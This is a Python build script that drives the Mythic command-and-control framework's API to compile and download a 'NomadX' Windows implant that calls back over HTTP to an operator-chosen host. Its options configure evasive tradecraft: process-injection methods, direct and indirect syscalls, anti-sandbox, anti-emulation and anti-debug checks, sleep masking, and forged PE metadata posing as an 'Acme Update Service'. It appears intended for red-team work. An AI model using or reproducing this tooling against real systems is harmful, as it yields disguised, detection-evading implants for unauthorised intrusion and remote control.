#!/usr/bin/env python3
"""Build a NomadX (http profile) payload through the Mythic REST/GraphQL API.

This is the Mythic counterpart to the AdaptixC2/Xenon plugins and the NomadX
repo's own builder. Unlike Xenon/httpx, NomadX uses Mythic's built-in ``http``
C2 profile, so there is no ``raw_c2_config`` file upload; the HTTP profile
parameters (callback host/port, URIs, headers, AESPSK, timing) are sent
directly in the payload definition.

Examples:
    plugin/mythic-nomadx/build_mythic_payload.py \\
        --callback-host http://192.168.88.13 \\
        --callback-port 80 \\
        --out dist/nomadx.exe

    plugin/mythic-nomadx/build_mythic_payload.py \\
        --source /home/dobin/repos/NomadX \\
        --install-dir /home/dobin/repos/mythic/InstalledServices/nomadx \\
        --callback-host http://192.168.88.13 \\
        --callback-port 80 \\
        --out dist/nomadx.exe

Credentials default to ``MYTHIC_ADMIN_USER``, ``MYTHIC_ADMIN_PASSWORD`` and
``HASURA_SECRET`` from the environment, falling back to ``~/repos/mythic/.env``
(override with ``--env-file`` or ``MYTHIC_ENV_FILE``). The ``.env`` file is
parsed with ``python-dotenv`` (see ``requirements.txt``).
"""

from __future__ import annotations

import argparse
import contextlib
import datetime as dt
import json
import os
import shutil
import ssl
import sys
import tempfile
import time
import urllib.error
import urllib.request
from pathlib import Path
from typing import Any, Iterator

REPO_ROOT = Path(__file__).resolve().parents[2]
if str(REPO_ROOT) not in sys.path:
    sys.path.insert(0, str(REPO_ROOT))

from dotenv import dotenv_values

from mutagen_ice.env import DEFAULT_CALLBACK_IP, env_value  # noqa: E402


def _default_callback_host() -> str:
    return f"http://{env_value('CALLBACK_IP', DEFAULT_CALLBACK_IP)}"

DEFAULT_BASE_URL = "https://127.0.0.1:7443"
DEFAULT_HASURA_URL = "http://127.0.0.1:8080/v1/graphql"
DEFAULT_MYTHIC_DIR = Path.home() / "repos" / "mythic"
DEFAULT_ENV_FILE = DEFAULT_MYTHIC_DIR / ".env"
DEFAULT_INSTALL_DIR = DEFAULT_MYTHIC_DIR / "InstalledServices" / "nomadx"
DEFAULT_USER_AGENT = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
)

# Only these tree entries are compiled/embedded by NomadX's Mythic builder.
# Keeping the sync selective preserves the service's main.py, tools/, and
# nomadx/mythic/ command definitions in the mounted install directory.
SOURCE_ENTRIES = (
    "build.zig",
    "build.zig.zon",
    "src",
    "nomadx/custom-donut",
)

PAYLOAD_QUERY = """
query GetPayload($uuid: String!) {
  payload(where: {uuid: {_eq: $uuid}}) {
    id
    uuid
    build_phase
    build_message
    build_stdout
    build_stderr
    description
    filemetum {
      agent_file_id
      filename
      size
    }
  }
}
"""


def load_dotenv(path: str | Path) -> dict[str, str]:
    """Parse a ``.env`` file with python-dotenv."""
    env_path = Path(path).expanduser()
    if not env_path.is_file():
        return {}
    try:
        values = dotenv_values(env_path)
    except OSError:
        return {}
    return {key: value for key, value in values.items() if value is not None}


def _default_value(env_name: str, dotenv: dict[str, str], fallback: str | None = None) -> str | None:
    value = os.environ.get(env_name)
    if value:
        return value
    value = dotenv.get(env_name)
    if value:
        return value
    return fallback


def _ssl_context(verify_tls: bool) -> ssl.SSLContext | None:
    if verify_tls:
        return None
    return ssl._create_unverified_context()


def _read_http_error(exc: urllib.error.HTTPError) -> str:
    try:
        return exc.read().decode("utf-8", errors="replace").strip()[:1000]
    except Exception:
        return ""


def _request(
    method: str,
    url: str,
    *,
    headers: dict[str, str] | None = None,
    data: bytes | None = None,
    timeout: float = 30.0,
    verify_tls: bool = False,
) -> bytes:
    request = urllib.request.Request(url, data=data, headers=headers or {}, method=method)
    context = _ssl_context(verify_tls) if url.lower().startswith("https://") else None
    try:
        with urllib.request.urlopen(request, timeout=timeout, context=context) as response:
            return response.read()
    except urllib.error.HTTPError as e:
        detail = _read_http_error(e)
        raise RuntimeError(
            f"{method} {url} failed: HTTP {e.code}" + (f" ({detail})" if detail else "")
        ) from e
    except (urllib.error.URLError, TimeoutError, OSError) as e:
        raise RuntimeError(f"{method} {url} failed: {e}") from e


def _request_json(
    method: str,
    url: str,
    *,
    headers: dict[str, str] | None = None,
    body: bytes | None = None,
    timeout: float = 30.0,
    verify_tls: bool = False,
) -> Any:
    raw = _request(
        method,
        url,
        headers=headers,
        data=body,
        timeout=timeout,
        verify_tls=verify_tls,
    )
    if not raw.strip():
        return None
    try:
        return json.loads(raw.decode("utf-8", errors="replace"))
    except ValueError as e:
        raise RuntimeError(f"{method} {url} returned invalid JSON: {e}") from e


def login(
    base_url: str,
    username: str,
    password: str,
    verify_tls: bool = False,
    timeout: float = 30.0,
) -> str:
    response = _request_json(
        "POST",
        f"{base_url.rstrip('/')}/auth",
        headers={"Content-Type": "application/json", "Accept": "application/json"},
        body=json.dumps({"username": username, "password": password}).encode("utf-8"),
        timeout=timeout,
        verify_tls=verify_tls,
    )
    if not isinstance(response, dict):
        raise RuntimeError(f"Authentication failed: {response}")
    token = response.get("access_token")
    if not token:
        raise RuntimeError(f"Authentication failed: {response}")
    return str(token)


def create_payload(
    base_url: str,
    token: str,
    payload_definition: dict,
    verify_tls: bool = False,
    timeout: float = 60.0,
) -> str:
    payload = {
        "selected_os": payload_definition["selected_os"],
        "payload_type": payload_definition["payload_type"],
        "filename": payload_definition["filename"],
        "description": payload_definition["description"],
        "commands": payload_definition.get("commands", []),
        "build_parameters": payload_definition.get("build_parameters", []),
        "c2_profiles": [
            {
                "c2_profile": payload_definition.get("c2_profile", "http"),
                "c2_profile_parameters": payload_definition["c2_profile_parameters"],
            }
        ],
    }
    response = _request_json(
        "POST",
        f"{base_url.rstrip('/')}/api/v1.4/createpayload_webhook",
        headers={
            "Authorization": f"Bearer {token}",
            "Content-Type": "application/json",
            "Accept": "application/json",
        },
        body=json.dumps({"input": {"payloadDefinition": json.dumps(payload)}}).encode("utf-8"),
        timeout=timeout,
        verify_tls=verify_tls,
    )
    payload_uuid = response.get("uuid") if isinstance(response, dict) else None
    if not payload_uuid:
        raise RuntimeError(f"Payload creation failed: {response}")
    return str(payload_uuid)


def wait_for_build(
    hasura_url: str,
    hasura_secret: str,
    payload_uuid: str,
    timeout: int = 180,
    poll_interval: float = 2.0,
    verify_tls: bool = False,
    quiet: bool = False,
) -> dict:
    headers = {
        "Content-Type": "application/json",
        "Accept": "application/json",
        "x-hasura-admin-secret": hasura_secret,
    }
    deadline = time.time() + timeout
    last_phase = None
    while time.time() < deadline:
        body = _request_json(
            "POST",
            hasura_url,
            headers=headers,
            body=json.dumps(
                {"query": PAYLOAD_QUERY, "variables": {"uuid": payload_uuid}}
            ).encode("utf-8"),
            timeout=30,
            verify_tls=verify_tls,
        )
        if not isinstance(body, dict):
            raise RuntimeError(f"GraphQL returned unexpected response: {body}")
        if body.get("errors"):
            raise RuntimeError(f"GraphQL error: {body['errors']}")
        rows = (body.get("data") or {}).get("payload", [])
        if rows:
            payload = rows[0]
            phase = payload.get("build_phase")
            if phase != last_phase and not quiet:
                print(f"[*] build_phase={phase}")
                last_phase = phase
            if phase in ("success", "error"):
                return payload
        time.sleep(min(max(poll_interval, 0.05), max(deadline - time.time(), 0.05)))
    raise TimeoutError(f"Timed out waiting for payload {payload_uuid} to finish building")


def download_payload(
    base_url: str,
    agent_file_id: str,
    out_path: str | Path,
    verify_tls: bool = False,
    timeout: float = 300.0,
) -> Path:
    url = f"{base_url.rstrip('/')}/direct/download/{agent_file_id}"
    data = _request("GET", url, timeout=timeout, verify_tls=verify_tls)
    destination = Path(out_path).expanduser()
    destination.parent.mkdir(parents=True, exist_ok=True)
    destination.write_bytes(data)
    return destination


def _sync_ignore(directory: str, names: list[str]) -> set[str]:
    ignored = set()
    for name in names:
        if name in ("__pycache__", ".git", ".pytest_cache"):
            ignored.add(name)
        elif name.endswith((".pyc", ".pyo")):
            ignored.add(name)
    return ignored


def _copy_entry(src: Path, dst: Path) -> None:
    if src.is_dir():
        shutil.copytree(src, dst, symlinks=True, ignore=_sync_ignore)
    else:
        dst.parent.mkdir(parents=True, exist_ok=True)
        shutil.copy2(src, dst)


def _remove_entry(path: Path) -> None:
    if path.is_dir() and not path.is_symlink():
        shutil.rmtree(path)
    elif path.exists() or path.is_symlink():
        path.unlink()


@contextlib.contextmanager
def synced_source(
    source: str | Path | None,
    install_dir: str | Path | None,
    restore: bool = True,
) -> Iterator[Path | None]:
    """Install a NomadX source tree for one Mythic build and restore it after.

    Only the entries the payload builder compiles/embeds (``SOURCE_ENTRIES``)
    are replaced, so the Mythic service files in the install directory survive.
    """
    if not source:
        yield None
        return
    src = Path(source).expanduser().resolve()
    dst = Path(install_dir).expanduser().resolve() if install_dir else DEFAULT_INSTALL_DIR.resolve()
    if not src.is_dir():
        raise RuntimeError(f"NomadX source directory not found: {src}")
    if not (src / "build.zig").is_file() or not (src / "src").is_dir():
        raise RuntimeError(
            f"NomadX source directory is incomplete (need build.zig and src/): {src}"
        )
    if src == dst:
        print(f"[*] NomadX source already installed at {dst}")
        yield dst
        return

    backup_dir: Path | None = None
    backed_up: set[str] = set()
    present: list[str] = []
    try:
        if restore:
            backup_dir = Path(tempfile.mkdtemp(prefix="mythic-nomadx-backup-"))
        for rel in SOURCE_ENTRIES:
            src_entry = src / rel
            dst_entry = dst / rel
            if not src_entry.exists():
                continue
            present.append(rel)
            if restore and dst_entry.exists():
                _copy_entry(dst_entry, backup_dir / rel)
                backed_up.add(rel)
            _remove_entry(dst_entry)
            _copy_entry(src_entry, dst_entry)
        print(f"[*] Synced NomadX source {src} -> {dst}")
        yield dst
    finally:
        try:
            if restore:
                for rel in present:
                    dst_entry = dst / rel
                    _remove_entry(dst_entry)
                    if rel in backed_up and backup_dir is not None:
                        _copy_entry(backup_dir / rel, dst_entry)
                if present:
                    print(f"[*] Restored NomadX service source {dst}")
        finally:
            if backup_dir is not None and backup_dir.exists():
                shutil.rmtree(backup_dir, ignore_errors=True)


def make_payload_definition(args: argparse.Namespace) -> dict:
    commands = [c.strip() for c in (args.commands or "").split(",") if c.strip()]
    build_parameters = [
        {"name": "output_type", "value": args.output_type},
        {"name": "alloc_strategy", "value": args.alloc_strategy},
        {"name": "sacrificial_process", "value": args.sacrificial_process},
        {"name": "pre_sleep_seconds", "value": int(args.pre_sleep_seconds)},
        {"name": "injection_step_delay_ms", "value": int(args.injection_step_delay_ms)},
        {"name": "require_domain_joined", "value": bool(args.require_domain_joined)},
        {"name": "enable_pe_metadata", "value": bool(args.enable_pe_metadata)},
        {"name": "pe_company", "value": args.pe_company},
        {"name": "pe_product", "value": args.pe_product},
        {"name": "injection_techniques", "value": args.injection_techniques},
        {"name": "default_injection_technique", "value": args.default_injection_technique},
        {"name": "use_direct_syscalls", "value": bool(args.use_direct_syscalls)},
        {"name": "syscall_mode", "value": args.syscall_mode},
        {"name": "enable_anti_sandbox", "value": bool(args.enable_anti_sandbox)},
        {"name": "enable_computational_delay", "value": bool(args.enable_computational_delay)},
        {"name": "enable_anti_emulation", "value": bool(args.enable_anti_emulation)},
        {"name": "enable_anti_debug", "value": bool(args.enable_anti_debug)},
        {"name": "verify_tls", "value": bool(args.c2_verify_tls)},
        {"name": "sleep_mask", "value": args.sleep_mask},
        {"name": "enable_dllmain_start", "value": bool(args.enable_dllmain_start)},
    ]

    headers = {"User-Agent": args.user_agent or DEFAULT_USER_AGENT}
    for raw in args.header or []:
        if ":" not in raw:
            raise ValueError(f"invalid --header {raw!r}; expected 'Name: Value'")
        name, value = raw.split(":", 1)
        headers[name.strip()] = value.strip()

    proxy_port = int(args.proxy_port or 0)
    c2_parameters = {
        "callback_port": int(args.callback_port),
        "killdate": args.killdate,
        "encrypted_exchange_check": bool(args.encrypted_exchange_check),
        "callback_jitter": int(args.callback_jitter),
        "headers": headers,
        "AESPSK": args.aespsk,
        "callback_host": args.callback_host or _default_callback_host(),
        "get_uri": args.get_uri.lstrip("/") if args.get_uri else args.get_uri,
        "post_uri": args.post_uri.lstrip("/") if args.post_uri else args.post_uri,
        "query_path_name": args.query_path_name,
        "proxy_host": args.proxy_host,
        "proxy_port": str(proxy_port) if proxy_port else "",
        "proxy_user": args.proxy_user,
        "proxy_pass": args.proxy_pass,
        "callback_interval": int(args.callback_interval),
    }

    return {
        "selected_os": args.selected_os,
        "payload_type": args.payload_type,
        "filename": args.filename,
        "description": args.description,
        "commands": commands,
        "build_parameters": build_parameters,
        "c2_profile": "http",
        "c2_profile_parameters": c2_parameters,
    }


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        description=__doc__,
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument("--base-url", default=DEFAULT_BASE_URL, help="Mythic API base URL (default: %(default)s)")
    parser.add_argument("--hasura-url", default=DEFAULT_HASURA_URL, help="Hasura GraphQL URL (default: %(default)s)")
    parser.add_argument("--env-file", default=None, help="Mythic .env file (default: ~/repos/mythic/.env)")
    parser.add_argument("--username", default=None)
    parser.add_argument("--password", default=None)
    parser.add_argument("--hasura-secret", default=None)
    parser.add_argument("--verify-tls", action="store_true", help="Verify Mythic HTTPS certificates")
    parser.add_argument("--payload-type", default="nomadx", help="Payload type (default: %(default)s)")
    parser.add_argument("--os", dest="selected_os", default="Windows", help="Target OS")
    parser.add_argument("--filename", default="nomadx", help="Payload filename")
    parser.add_argument(
        "--description",
        default="Built from mythic-nomadx plugin",
        help="Payload description",
    )
    parser.add_argument(
        "--commands",
        default="",
        help="Comma-separated command names (NomadX includes all registered commands regardless)",
    )

    # HTTP C2 profile parameters.
    parser.add_argument(
        "--callback-host", "--callback-domain", dest="callback_host",
        default=None,
        help="HTTP listener callback host, scheme://host without port (default: http://$CALLBACK_IP)",
    )
    parser.add_argument("--callback-port", type=int, default=80, help="HTTP listener port (default: %(default)s)")
    parser.add_argument("--callback-interval", type=int, default=10)
    parser.add_argument("--callback-jitter", type=int, default=23)
    parser.add_argument(
        "--killdate",
        default=(dt.datetime.now(dt.timezone.utc).date() + dt.timedelta(days=365)).isoformat(),
        help="Kill date YYYY-MM-DD (default: today + 365 days)",
    )
    parser.add_argument("--get-uri", default="index", help="HTTP GET URI without leading slash")
    parser.add_argument("--post-uri", default="data", help="HTTP POST URI without leading slash")
    parser.add_argument("--query-path-name", default="q", help="GET query parameter name")
    parser.add_argument("--user-agent", default=DEFAULT_USER_AGENT)
    parser.add_argument("--header", action="append", default=None, help="Extra HTTP header 'Name: Value'")
    parser.add_argument(
        "--aespsk", default="aes256_hmac", choices=["aes256_hmac", "none"],
        help="HTTP profile AESPSK choice (default: %(default)s)",
    )
    parser.add_argument(
        "--encrypted-exchange-check", action=argparse.BooleanOptionalAction, default=True,
        help="HTTP profile encrypted_exchange_check value",
    )
    parser.add_argument("--proxy-host", default="")
    parser.add_argument("--proxy-port", type=int, default=0)
    parser.add_argument("--proxy-user", default="")
    parser.add_argument("--proxy-pass", default="")

    # NomadX build parameters.
    parser.add_argument(
        "--output-type", default="exe", choices=["exe", "dll", "shellcode"],
        help="NomadX output type (default: %(default)s)",
    )
    parser.add_argument(
        "--alloc-strategy", default="memory_hole", choices=["memory_hole", "standard"],
    )
    parser.add_argument("--sacrificial-process", default="")
    parser.add_argument("--pre-sleep-seconds", type=int, default=0)
    parser.add_argument("--injection-step-delay-ms", type=int, default=0)
    parser.add_argument(
        "--require-domain-joined", action=argparse.BooleanOptionalAction, default=False
    )
    parser.add_argument(
        "--enable-pe-metadata", action=argparse.BooleanOptionalAction, default=True
    )
    parser.add_argument("--pe-company", default="Acme Corporation")
    parser.add_argument("--pe-product", default="Acme Update Service")
    parser.add_argument(
        "--injection-techniques",
        default="all",
        choices=["all", "stealth", "remote", "earlycascade", "callback", "overload",
                 "fiber", "threadless", "kct", "poolparty", "none"],
    )
    parser.add_argument(
        "--default-injection-technique",
        default="none",
        choices=["none", "earlycascade", "module_overload", "callback", "fiber",
                 "threadless", "kct", "poolparty"],
    )
    parser.add_argument(
        "--use-direct-syscalls", action=argparse.BooleanOptionalAction, default=True
    )
    parser.add_argument(
        "--syscall-mode", default="indirect", choices=["indirect", "direct", "none"]
    )
    parser.add_argument(
        "--enable-anti-sandbox", action=argparse.BooleanOptionalAction, default=True
    )
    parser.add_argument(
        "--enable-computational-delay", action=argparse.BooleanOptionalAction, default=True
    )
    parser.add_argument(
        "--enable-anti-emulation", action=argparse.BooleanOptionalAction, default=True
    )
    parser.add_argument(
        "--enable-anti-debug", action=argparse.BooleanOptionalAction, default=False
    )
    parser.add_argument(
        "--c2-verify-tls", dest="c2_verify_tls", action=argparse.BooleanOptionalAction, default=True,
        help="NomadX build parameter verify_tls (validate C2 TLS cert; default: true)",
    )
    parser.add_argument(
        "--sleep-mask", default="ekko",
        choices=["none", "ekko", "ekko_heap", "rc4_text", "rtl_data"],
    )
    parser.add_argument(
        "--enable-dllmain-start", action=argparse.BooleanOptionalAction, default=False
    )

    parser.add_argument("--timeout", type=int, default=180, help="Build wait timeout in seconds")
    parser.add_argument(
        "--source",
        metavar="DIR",
        help="NomadX source tree to sync into Mythic for this build",
    )
    parser.add_argument(
        "--install-dir",
        metavar="DIR",
        default=str(DEFAULT_INSTALL_DIR),
        help="Host-mounted Mythic NomadX service directory (default: %(default)s)",
    )
    parser.add_argument(
        "--keep-source",
        action="store_true",
        help="Do not restore --install-dir after the build",
    )
    parser.add_argument(
        "--out",
        "-o",
        metavar="FILE",
        default=None,
        help="Download the built payload to this file",
    )
    return parser


def run_build(args: argparse.Namespace) -> int:
    env_file = args.env_file or os.environ.get("MYTHIC_ENV_FILE") or str(DEFAULT_ENV_FILE)
    dotenv = load_dotenv(env_file)
    username = args.username or _default_value("MYTHIC_ADMIN_USER", dotenv)
    password = args.password or _default_value("MYTHIC_ADMIN_PASSWORD", dotenv)
    hasura_secret = args.hasura_secret or _default_value("HASURA_SECRET", dotenv)
    if not username or not password:
        print(
            "error: set --username/--password or MYTHIC_ADMIN_USER/MYTHIC_ADMIN_PASSWORD",
            file=sys.stderr,
        )
        return 2
    if not hasura_secret:
        print("error: set --hasura-secret or HASURA_SECRET", file=sys.stderr)
        return 2

    try:
        payload_definition = make_payload_definition(args)
    except ValueError as e:
        print(f"error: {e}", file=sys.stderr)
        return 2

    base_url = args.base_url
    verify_tls = bool(args.verify_tls)

    try:
        with synced_source(
            args.source,
            args.install_dir if args.source else None,
            restore=not args.keep_source,
        ):
            print(f"[*] Authenticating to {base_url} as {username}")
            token = login(base_url, str(username), str(password), verify_tls=verify_tls)

            print(
                "[*] Submitting NomadX payload build request "
                f"(http profile {args.callback_host or _default_callback_host()}:{args.callback_port})"
            )
            payload_uuid = create_payload(
                base_url,
                token,
                payload_definition,
                verify_tls=verify_tls,
            )
            print(f"[+] Payload UUID: {payload_uuid}")

            print("[*] Waiting for build to finish")
            payload = wait_for_build(
                args.hasura_url,
                str(hasura_secret),
                payload_uuid,
                args.timeout,
                verify_tls=verify_tls,
            )

            print(f"[*] Result: {payload['build_phase']}")
            print("--- Build message ---")
            print(payload.get("build_message") or "")
            if payload.get("build_stdout"):
                print("--- Stdout ---")
                print(payload["build_stdout"])
            if payload.get("build_stderr"):
                print("--- Stderr ---")
                print(payload["build_stderr"])

            filemeta = payload.get("filemetum") or {}
            if isinstance(filemeta, list):
                filemeta = filemeta[0] if filemeta else {}
            if filemeta:
                file_id_out = filemeta.get("agent_file_id")
                print(f"[*] Output file: {file_id_out} ({filemeta.get('size')} bytes)")
                if file_id_out:
                    print(
                        f"[*] Download URL: {base_url.rstrip('/')}/direct/download/{file_id_out}"
                    )
            if payload.get("build_phase") != "success":
                return 1
            if args.out:
                if not filemeta or not filemeta.get("agent_file_id"):
                    print("error: build succeeded but no output file metadata was returned", file=sys.stderr)
                    return 1
                destination = download_payload(
                    base_url,
                    str(filemeta["agent_file_id"]),
                    args.out,
                    verify_tls=verify_tls,
                )
                print(f"[+] Payload downloaded to {destination} ({destination.stat().st_size} bytes)")
            return 0
    except (RuntimeError, TimeoutError, OSError) as e:
        print(f"error: {e}", file=sys.stderr)
        return 1


def main(argv: list[str] | None = None) -> int:
    args = build_parser().parse_args(argv)
    return run_build(args)


if __name__ == "__main__":
    sys.exit(main())
